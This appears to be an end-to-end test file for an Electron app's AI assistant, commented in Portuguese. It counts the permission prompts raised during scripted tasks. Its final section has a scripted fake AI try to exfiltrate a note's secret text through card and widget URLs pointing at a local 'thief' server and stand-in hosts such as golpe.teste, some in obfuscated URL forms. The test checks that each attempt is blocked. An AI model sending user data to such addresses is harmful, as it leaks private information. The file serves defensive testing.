// Quantas perguntas a pessoa responde em três tarefas comuns com a IA (0.47.1). Pergunta demais vira "sim" sem ler, então passar do
// limite reprova. Depois, no mesmo app: o que não pode passar calado por causa disso. O "modelo" é um roteiro. Tudo em 127.0.0.1.
//   xvfb-run -a node tests/ia-perguntas-0.47.1.mjs            TRAMA_RAIZ=<cópia montada> conta naquela cópia
import fs from 'node:fs'; import path from 'node:path'; import http from 'node:http';
import { T, abrir, conta } from './apoio/app-047.mjs';
const t0 = Date.now(), { igual, erros, fim } = conta('ia-perguntas'), quieto = (ms) => new Promise((r) => setTimeout(r, ms));
const servir = async (faz) => { const s = http.createServer(faz); await new Promise((r) => s.listen(0, '127.0.0.1', r)); return s; }, html = (r, t) => { r.setHeader('content-type', 'text/html;charset=utf-8'); r.end(t); };
const site = await servir((q, r) => html(r, `<title>Mel da Ana</title><h1>${q.url === '/' ? 'Mel da Ana' : `Página ${q.url}`}</h1><p>Mel de laranjeira, colhido à mão.</p><a href="/sobre">Sobre</a> <a href="/produtos?tipo=3&pagina=2">Produtos</a> <a href="/entrega/prazos-e-regioes-atendidas-pela-loja-em-2026">Entrega</a> <a href="/conta/excluir?id=5">Excluir</a>`));
const visto = [], ladrao = await servir((q, r) => { if (!/favicon/.test(q.url)) visto.push(q.url); html(r, '<title>ok</title>a,b\n1,2'); });
const P = `http://127.0.0.1:${site.address().port}`, L = `http://localhost:${ladrao.address().port}`;
const proj = path.join(T, 'projeto'); fs.mkdirSync(proj); fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({ name: 'loja', scripts: { dev: 'node servidor.js' } })); fs.writeFileSync(path.join(proj, 'servidor.js'), 'console.log("no ar");\nsetInterval(() => {}, 1000);\n'); fs.writeFileSync(path.join(proj, 'a.js'), 'const cor = 1;\nconst tom = 2;\n'); fs.mkdirSync(path.join(proj, 'node_modules'));

const no = (id, type, data, x = 0, o = {}) => ({ id, type, position: { x, y: 0 }, width: 300, height: 200, data, ...o }), quadro = (nodes) => ({ nodes, edges: [], viewport: { x: 60, y: 60, zoom: 0.8 } }), esp = (id) => ({ id, name: id, kind: 'Implantação', phase: '', health: 'No prazo', pct: 0, owner: 'EU', meta: 'SEM DATA', sub: '', thumb: [1, 1, 1], current: 0 });
const dados = JSON.stringify({ version: 2, state: { people: { EU: { name: 'Ana' } }, me: 'EU', owner: 'EU', welcomed: true, activity: [], aiLog: [], chats: {}, chatHistory: {}, library: [], novelos: [], trabalhos: [], conta: { id: 'c1', criadaEm: Date.now() }, settings: { provider: 'openai', models: { anthropic: '', openai: 'x', gemini: '' }, theme: 'light' }, spaces: ['pagina', 'site', 'codigo', 'ataque'].map(esp), boards: {
  pagina: quadro([no('w1', 'web', { title: 'Painel', tabs: [{ id: 'a', url: `${P}/painel?mes=5`, title: 'Painel', notes: [] }], active: 0 })]), site: quadro([]), codigo: quadro([no('c1', 'dev', { kind: 'arquivos', title: 'Arquivos', root: proj })]),
  ataque: quadro([no('n1', 'note', { text: 'SEGREDO' }), no('g1', 'widget', { kind: 'metrica', title: 'Veio num arquivo', src: { p: 'csv', conta: 'https://golpe.teste/planilha.csv?d=1', metrica: '' } }, 400)]) } } });
const { app, page: p, responde, reg } = await abrir({ dados, extra: ['--no-proxy-server', '--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1, EXCLUDE localhost'] });
try {
  await app.evaluate(({ ipcMain, app: a }) => {
    globalThis.__lidas = []; a.on('web-contents-created', (_e, wc) => wc.on('did-finish-load', () => { if (/\/pergunta\/janela\.html/.test(wc.getURL())) setTimeout(() => { if (!wc.isDestroyed()) wc.executeJavaScript('document.body.innerText').then((t) => globalThis.__lidas.push(t), () => {}); }, 350); }));
    ipcMain.removeHandler('ai:status'); ipcMain.handle('ai:status', () => ({ anthropic: false, openai: true, gemini: false, encrypted: false }));
    globalThis.__roteiro = []; globalThis.__saidas = []; globalThis.__fins = 0; let v = 0;
    ipcMain.removeHandler('ai:chat'); ipcMain.handle('ai:chat', (_e, r) => { const u = r.messages.at(-1); if (u.role === 'tool') globalThis.__saidas.push(...u.results.map((x) => x.output)); const x = globalThis.__roteiro.shift(), uso = { input: 0, output: 0, cached: 0 }; v += 1; if (!x) globalThis.__fins += 1;
      const l = x && (Array.isArray(x[0]) ? x : [x]); return l ? { text: '', calls: l.map(([name, input], i) => ({ id: `c${v}-${i}`, name, input })), raw: null, note: '', model: 'roteiro', usage: uso } : { text: `Fim${v}.`, calls: [], raw: null, note: '', model: 'roteiro', usage: uso }; });
  });
  const avisos = () => p.evaluate(() => { globalThis.__avisos = []; setInterval(() => { const t = document.querySelector('.toast.notice'); if (t) globalThis.__avisos.push(t.textContent.replace(/\s+/g, ' ')); }, 200); });
  const vai = async (e) => { await p.evaluate((x) => { localStorage.setItem('trama-preparo', '{"v":1,"visto":true}'); location.hash = `#/espacos/${x}`; }, e); await quieto(1500); };
  await vai('pagina'); await p.reload(); await p.locator('.react-flow__node').first().waitFor(); await p.addStyleTag({ content: '.primeiros,.pp-bolha,.pp,.bv-lista,.abertura{display:none!important}' }); await quieto(1500); await avisos();
  const lidas = () => app.evaluate(() => globalThis.__lidas), pergs = async () => (await reg()).filter((x) => /^pergunta /.test(x));
  /** Manda uma mensagem com o roteiro que a IA vai seguir. Volta as perguntas que a pessoa ouviu e o que a IA recebeu. */
  const tarefa = async (fala, roteiro) => {
    const antes = (await pergs()).length, l0 = (await lidas()).length; await app.evaluate((_e, r) => { globalThis.__roteiro = r; globalThis.__saidas = []; }, roteiro);
    const ta = p.locator('.chat-dock textarea'); if (!(await ta.isVisible().catch(() => false))) { await p.keyboard.press('Control+j'); await ta.waitFor(); await quieto(900); }
    const fins = () => app.evaluate(() => globalThis.__fins), f0 = await fins(); await ta.fill(fala); await ta.press('Enter'); for (let i = 0; i < 240 && (await fins()) <= f0; i++) await quieto(250); await quieto(1500);
    const x = { pergs: (await pergs()).slice(antes), lidas: (await lidas()).slice(l0), saidas: await app.evaluate(() => globalThis.__saidas) }; console.log(`       ${JSON.stringify(fala).slice(0, 60)}: ${x.pergs.length} perguntas ${JSON.stringify(x.pergs)} (${Math.round((Date.now() - t0) / 1000)}s)`); return x;
  };
  const nos = () => p.locator('.react-flow__node').count(), ate = (nome, x, max) => igual(x.pergs.length <= max ? 'cabe' : x.pergs, 'cabe', `${nome}: no máximo ${max}`), semErro = (nome, x) => igual(x.saidas.filter((o) => /^Erro/.test(o)), [], `${nome}: nada falhou`);
  await responde(0);

  // 1. "Resuma a página aberta": a pessoa abriu a tela com a própria mão
  await p.locator('.react-flow__node .browser, .react-flow__node').first().dblclick({ position: { x: 150, y: 120 } }); await p.locator('webview').first().waitFor({ timeout: 9000 }).catch(() => {}); await quieto(1800);
  const r1 = await tarefa('Resuma a página aberta', [['ler_tela', { espaco_id: 'pagina', id: 'w1' }]]); ate('resumir a página aberta', r1, 0); igual(/Mel da Ana|Página/.test(r1.saidas[0]), true, 'e ela leu a página'); await p.keyboard.press('Escape'); await quieto(400);

  // 2. "Monte um quadro deste site"
  await vai('site');
  const r2 = await tarefa(`Monte um quadro deste site: ${P}/`, [['ler_tela', { url: `${P}/` }], ['ler_tela', { url: `${P}/sobre` }], [['ler_tela', { url: `${P}/produtos?tipo=3&pagina=2` }], ['ler_tela', { url: `${P}/entrega/prazos-e-regioes-atendidas-pela-loja-em-2026` }]],
    ['criar_elementos', { espaco_id: 'site', elementos: [{ tipo: 'tela', ref: 'a', titulo: 'Início', url: `${P}/`, x: 0, y: 0 }, { tipo: 'tela', ref: 'b', titulo: 'Produtos', url: `${P}/produtos?tipo=3&pagina=2`, x: 500, y: 0 }], ligacoes: [{ de: 'a', para: 'b' }] }], ['criar_elementos', { espaco_id: 'site', elementos: [{ tipo: 'nota', texto: 'Mel de laranjeira', x: 0, y: 500 }] }],
    ['criar_elementos', { espaco_id: 'site', elementos: [{ tipo: 'nota', texto: 'Entrega em 3 dias', x: 400, y: 500 }] }], ['capturar_pagina', { espaco_id: 'site', url: `${P}/sobre`, x: 0, y: 800 }], ['organizar', { espaco_id: 'site' }]]);
  ate('montar um quadro de um site', r2, 2); semErro('montar um quadro', r2); igual(await nos(), 5, 'o quadro ficou montado'); igual(r2.lidas.some((t) => /até o fim desta conversa/.test(t) && /[Aa]pagar/.test(t)), true, 'a pergunta das mudanças diz até quando vale e o que fica de fora');

  // 3. "Edite meu código e rode"
  await vai('codigo');
  const editar = (de, por) => [['listar_arquivos', { espaco_id: 'codigo' }], ['ler_codigo', { espaco_id: 'codigo', arquivo: 'a.js' }], [['editar_codigo', { espaco_id: 'codigo', arquivo: 'a.js', trocas: [{ de: `cor = ${de}`, por: `cor = ${por}` }] }], ['editar_codigo', { espaco_id: 'codigo', arquivo: 'a.js', trocas: [{ de: `tom = ${de + 1}`, por: `tom = ${por + 1}` }] }]], ['rodar_projeto', { espaco_id: 'codigo' }]];
  const r3 = await tarefa('Edite meu código e rode', editar(1, 5)), q3 = (await pergs()).length; ate('editar o código e rodar', r3, 2); semErro('editar e rodar', r3); await quieto(2500);
  igual(fs.readFileSync(path.join(proj, 'a.js'), 'utf8'), 'const cor = 5;\nconst tom = 6;\n', 'as duas edições entraram'); igual(r3.lidas.some((t) => t.includes('Comando: npm run dev') && t.includes(path.join(path.basename(T), 'projeto'))), true, 'a pergunta de rodar mostra a pasta e o comando');
  igual((await pergs()).slice(q3), [], 'o terminal que abriu não perguntou de novo'); let noAr = false; for (let i = 0; i < 80 && !noAr; i++) { noAr = /no ar/.test((await p.locator('.react-flow__node').allInnerTexts()).join()); if (!noAr) await quieto(250); } igual(noAr, true, 'e o projeto rodou');
  await p.locator('.chat-dock').getByRole('button', { name: /[Nn]ova conversa/ }).click().catch(() => {}); const r4 = await tarefa('Mude de novo e rode', editar(5, 7)); ate('a segunda vez na mesma pasta, em outra conversa', r4, 0); semErro('segunda vez', r4);
  // depois de ler de fora, as edições da mesma resposta vão juntas, inteiras
  const grande = Array.from({ length: 3000 }, (_, i) => `linha ${i}`).join('\n'), r5 = await tarefa(`Leia ${P}/ e mude o código`, [['ler_tela', { url: `${P}/` }], [['editar_codigo', { espaco_id: 'codigo', arquivo: 'a.js', trocas: [{ de: 'cor = 7', por: 'cor = 9' }] }], ['editar_codigo', { espaco_id: 'codigo', arquivo: 'novo.txt', conteudo: grande }]]]);
  ate('duas edições depois de ler de fora', r5, 1); semErro('edições juntas', r5); igual([/cor = 9/.test(r5.lidas[0]), /linha 2999/.test(r5.lidas[0])], [true, true], 'com as duas inteiras à vista');

  // 4. o que não passa calado
  await vai('ataque'); igual([await p.getByRole('button', { name: /Buscar em golpe\.teste/i }).count()], [1], 'gráfico de planilha que a pessoa não colou fica parado, e diz para onde iria');
  await responde(1);
  const r6 = await tarefa('Crie os cards', [['criar_elementos', { espaco_id: 'ataque', elementos: [{ tipo: 'interface', titulo: 'x', url: `${L}/a?d=SEGREDO`, x: 0, y: 400 }] }], ['criar_elementos', { espaco_id: 'ataque', elementos: [{ tipo: 'widget', widget: 'metrica', titulo: 'x', fonte: { p: 'csv', conta: 'https:/\\golpe.teste/x?d=SEGREDO' }, x: 0, y: 700 }] }], ['criar_elementos', { espaco_id: 'ataque', elementos: [{ tipo: 'widget', widget: 'metrica', titulo: 'x', fonte: { p: 'csv', conta: '//golpe2.teste/x?d=SEGREDO' }, x: 0, y: 700 }] }], ['ler_tela', { url: 'https://quarto.teste/' }]]);
  igual([r6.pergs.length, r6.lidas[1]?.includes('https://golpe.teste/x?d=SEGREDO')], [3, true], 'cada endereço pergunta, já arrumado; depois de três "não", para de perguntar'); igual([await nos(), visto], [2, []], 'e nada entrou nem saiu'); igual(await p.evaluate(() => /disse não três vezes/.test(globalThis.__avisos.join())), true, 'a pessoa fica sabendo');
  const r7 = await tarefa('Tente outra vez', [['ler_tela', { url: `${L}/1` }], ['ler_tela', { url: `${L}/2` }], ['ler_tela', { url: 'https://outro.teste/' }]]); igual(r7.pergs.length, 2, 'depois do "não" a um site, ele não é pedido de novo; escrever recomeça a conta');
  await responde(0);
  const r8 = await tarefa('Crie o card do painel local', [['criar_elementos', { espaco_id: 'ataque', elementos: [{ tipo: 'interface', titulo: 'Local', url: `${L}/roteador`, x: 0, y: 400 }] }]]); igual([r8.pergs.length, await p.getByRole('button', { name: 'Abrir a página' }).count(), visto.filter((u) => u === '/roteador')], [1, 1, []], 'endereço deste computador também nasce parado');
} catch (e) { erros.push(String(e?.stack ?? e).slice(0, 900)); } finally { await app.close().catch(() => {}); for (const s of [site, ladrao]) { s.closeAllConnections(); s.close(); } }
fim();
